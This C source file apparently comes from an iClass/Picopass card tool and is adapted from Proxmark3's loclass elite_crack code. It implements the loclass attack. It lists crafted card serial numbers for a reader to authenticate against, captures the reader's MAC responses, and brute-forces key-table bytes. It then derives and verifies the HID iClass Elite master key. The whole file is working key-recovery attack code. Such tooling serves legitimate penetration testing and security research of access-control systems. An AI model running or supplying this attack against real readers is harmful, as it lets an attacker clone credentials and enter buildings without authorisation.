/* See COPYING.txt for license details. */

/*
 * Incremental loclass offline key recovery.
 * Adapted from Proxmark3 loclass/elite_crack.c (GPLv3).
 * Copyright (C) 2014 Martin Holst Swende and Proxmark3 contributors.
 */

#include "picopass_loclass.h"
#include "picopass_cipher.h"
#include <string.h>

#define LOCLASS_CRACKED 0x0100U
#define LOCLASS_BEING_CRACKED 0x0200U
#define LOCLASS_FLAGS (LOCLASS_CRACKED | LOCLASS_BEING_CRACKED)
#define LOCLASS_NO_BRUTE_POSITION 0xFFU

static const uint8_t loclass_csns[PICOPASS_LOCLASS_CSN_COUNT][8] = {
    {0x01, 0x0A, 0x0F, 0xFF, 0xF7, 0xFF, 0x12, 0xE0},
    {0x0C, 0x06, 0x0C, 0xFE, 0xF7, 0xFF, 0x12, 0xE0},
    {0x10, 0x97, 0x83, 0x7B, 0xF7, 0xFF, 0x12, 0xE0},
    {0x13, 0x97, 0x82, 0x7A, 0xF7, 0xFF, 0x12, 0xE0},
    {0x07, 0x0E, 0x0D, 0xF9, 0xF7, 0xFF, 0x12, 0xE0},
    {0x14, 0x96, 0x84, 0x76, 0xF7, 0xFF, 0x12, 0xE0},
    {0x17, 0x96, 0x85, 0x71, 0xF7, 0xFF, 0x12, 0xE0},
    {0xCE, 0xC5, 0x0F, 0x77, 0xF7, 0xFF, 0x12, 0xE0},
    {0xD2, 0x5A, 0x82, 0xF8, 0xF7, 0xFF, 0x12, 0xE0},
};

const uint8_t *picopass_loclass_csn(uint8_t index)
{
    return index < PICOPASS_LOCLASS_CSN_COUNT ? loclass_csns[index] : NULL;
}

void picopass_loclass_capture_init(PicopassLoclassCapture *capture)
{
    if(capture != NULL) memset(capture, 0, sizeof(*capture));
}

bool picopass_loclass_capture_complete(const PicopassLoclassCapture *capture)
{
    return capture != NULL && capture->count == PICOPASS_LOCLASS_MAX_RECORDS;
}

PicopassLoclassCaptureResult picopass_loclass_capture_add(
    PicopassLoclassCapture *capture, const uint8_t csn[8], const uint8_t epurse[8],
    const uint8_t nr[4], const uint8_t mac[4], const uint8_t standard_div_key[8])
{
    if(capture == NULL || csn == NULL || epurse == NULL || nr == NULL || mac == NULL) {
        return PICOPASS_LOCLASS_CAPTURE_INVALID;
    }
    if(capture->count >= PICOPASS_LOCLASS_MAX_RECORDS) {
        return PICOPASS_LOCLASS_CAPTURE_FULL;
    }

    uint8_t ccnr[12];
    memcpy(ccnr, epurse, 8);
    memcpy(&ccnr[8], nr, 4);
    if(standard_div_key != NULL) {
        uint8_t standard_mac[4];
        picopass_iclass_calc_mac(ccnr, standard_div_key, standard_mac);
        if(memcmp(standard_mac, mac, 4) == 0) {
            return PICOPASS_LOCLASS_CAPTURE_STANDARD_KEY;
        }
    }

    PicopassLoclassRecord *record = &capture->records[capture->count++];
    memcpy(record->csn, csn, 8);
    memcpy(record->cc_nr, ccnr, sizeof(ccnr));
    memcpy(record->mac, mac, 4);
    return PICOPASS_LOCLASS_CAPTURE_STORED;
}

bool picopass_loclass_capture_series(const PicopassLoclassCapture *capture, uint8_t phase,
                                     PicopassLoclassRecord out[PICOPASS_LOCLASS_CSN_COUNT])
{
    if(capture == NULL || out == NULL || phase >= PICOPASS_LOCLASS_PER_CSN ||
       capture->count != PICOPASS_LOCLASS_MAX_RECORDS) {
        return false;
    }
    for(uint8_t i = 0; i < PICOPASS_LOCLASS_CSN_COUNT; i++) {
        out[i] = capture->records[i * PICOPASS_LOCLASS_PER_CSN + phase];
    }
    return true;
}

static void loclass_fail_record(PicopassLoclassSolver *solver)
{
    for(uint8_t i = 0; i < solver->recover_count; i++) {
        solver->keytable[solver->recover_indices[i]] &= ~LOCLASS_BEING_CRACKED;
    }
    solver->active = false;
    solver->result = PICOPASS_LOCLASS_ERROR;
}

static bool loclass_start_record(PicopassLoclassSolver *solver)
{
    const PicopassLoclassRecord *record = &solver->records[solver->record_index];
    picopass_iclass_hash1(record->csn, solver->key_indices);
    solver->recover_count = 0;

    for(uint8_t i = 0; i < 8; i++) {
        const uint8_t index = solver->key_indices[i];
        if((solver->keytable[index] & LOCLASS_FLAGS) != 0) continue;
        if(solver->recover_count >= 3) {
            loclass_fail_record(solver);
            return false;
        }
        solver->recover_indices[solver->recover_count++] = index;
        solver->keytable[index] |= LOCLASS_BEING_CRACKED;
    }

    if(solver->recover_count == 0) {
        solver->record_index++;
        return true;
    }

    for(uint8_t i = 0; i < 8; i++) {
        solver->brute_positions[i] = LOCLASS_NO_BRUTE_POSITION;
        for(uint8_t j = 0; j < solver->recover_count; j++) {
            if(solver->key_indices[i] == solver->recover_indices[j]) {
                solver->brute_positions[i] = j;
                break;
            }
        }
        if(solver->brute_positions[i] == LOCLASS_NO_BRUTE_POSITION) {
            solver->selected[i] = solver->keytable[solver->key_indices[i]] & 0xFFU;
        }
    }

    solver->candidate = 0;
    solver->candidate_end = (uint32_t)1U << (8U * solver->recover_count);
    solver->active = true;
    return true;
}

bool picopass_loclass_solver_init(PicopassLoclassSolver *solver,
                                  const PicopassLoclassRecord *records,
                                  size_t record_count)
{
    if(solver == NULL || records == NULL || record_count == 0 ||
       record_count > PICOPASS_LOCLASS_MAX_RECORDS) {
        return false;
    }
    memset(solver, 0, sizeof(*solver));
    solver->records = records;
    solver->record_count = record_count;
    solver->result = PICOPASS_LOCLASS_RUNNING;
    return true;
}

PicopassLoclassResult picopass_loclass_solver_step(PicopassLoclassSolver *solver,
                                                   uint32_t candidate_budget)
{
    if(solver == NULL) return PICOPASS_LOCLASS_ERROR;
    if(solver->result != PICOPASS_LOCLASS_RUNNING) return solver->result;

    uint32_t used = 0;
    while(used < candidate_budget && solver->result == PICOPASS_LOCLASS_RUNNING) {
        if(!solver->active) {
            if(solver->record_index >= solver->record_count) {
                solver->result = PICOPASS_LOCLASS_COMPLETE;
                break;
            }
            if(!loclass_start_record(solver)) break;
            if(!solver->active) continue;
        }

        const PicopassLoclassRecord *record = &solver->records[solver->record_index];
        const uint32_t candidate = solver->candidate++;
        used++;

        for(uint8_t i = 0; i < 8; i++) {
            const uint8_t position = solver->brute_positions[i];
            if(position != LOCLASS_NO_BRUTE_POSITION) {
                solver->selected[i] = (candidate >> (position * 8U)) & 0xFFU;
            }
        }

        uint8_t selected_standard[8];
        uint8_t div_key[8];
        uint8_t mac[4];
        picopass_iclass_permute_key_rev(solver->selected, selected_standard);
        picopass_iclass_calc_div_key(record->csn, selected_standard, div_key);
        picopass_iclass_calc_mac(record->cc_nr, div_key, mac);

        if(memcmp(mac, record->mac, 4) == 0) {
            for(uint8_t i = 0; i < solver->recover_count; i++) {
                solver->keytable[solver->recover_indices[i]] =
                    LOCLASS_CRACKED | ((candidate >> (i * 8U)) & 0xFFU);
            }
            solver->active = false;
            solver->record_index++;
        } else if(solver->candidate >= solver->candidate_end) {
            loclass_fail_record(solver);
        }
    }
    return solver->result;
}

uint8_t picopass_loclass_recovered_first16(const PicopassLoclassSolver *solver)
{
    if(solver == NULL) return 0;
    uint8_t recovered = 0;
    for(uint8_t i = 0; i < 16; i++) {
        if((solver->keytable[i] & LOCLASS_CRACKED) != 0) recovered++;
    }
    return recovered;
}

bool picopass_loclass_solver_finish(PicopassLoclassSolver *solver, uint8_t key[8])
{
    if(solver == NULL || key == NULL || solver->result != PICOPASS_LOCLASS_COMPLETE) {
        return false;
    }

    uint8_t first16[16];
    for(uint8_t i = 0; i < 16; i++) {
        if((solver->keytable[i] & LOCLASS_CRACKED) == 0) return false;
        first16[i] = solver->keytable[i] & 0xFFU;
    }
    if(!picopass_iclass_calculate_master_key(first16, key)) return false;

    for(size_t i = 0; i < solver->record_count; i++) {
        const PicopassLoclassRecord *record = &solver->records[i];
        uint8_t div_key[8];
        uint8_t mac[4];
        picopass_iclass_calc_div_key_elite(record->csn, key, div_key);
        picopass_iclass_calc_mac(record->cc_nr, div_key, mac);
        if(memcmp(mac, record->mac, 4) != 0) {
            memset(key, 0, 8);
            return false;
        }
    }
    return true;
}
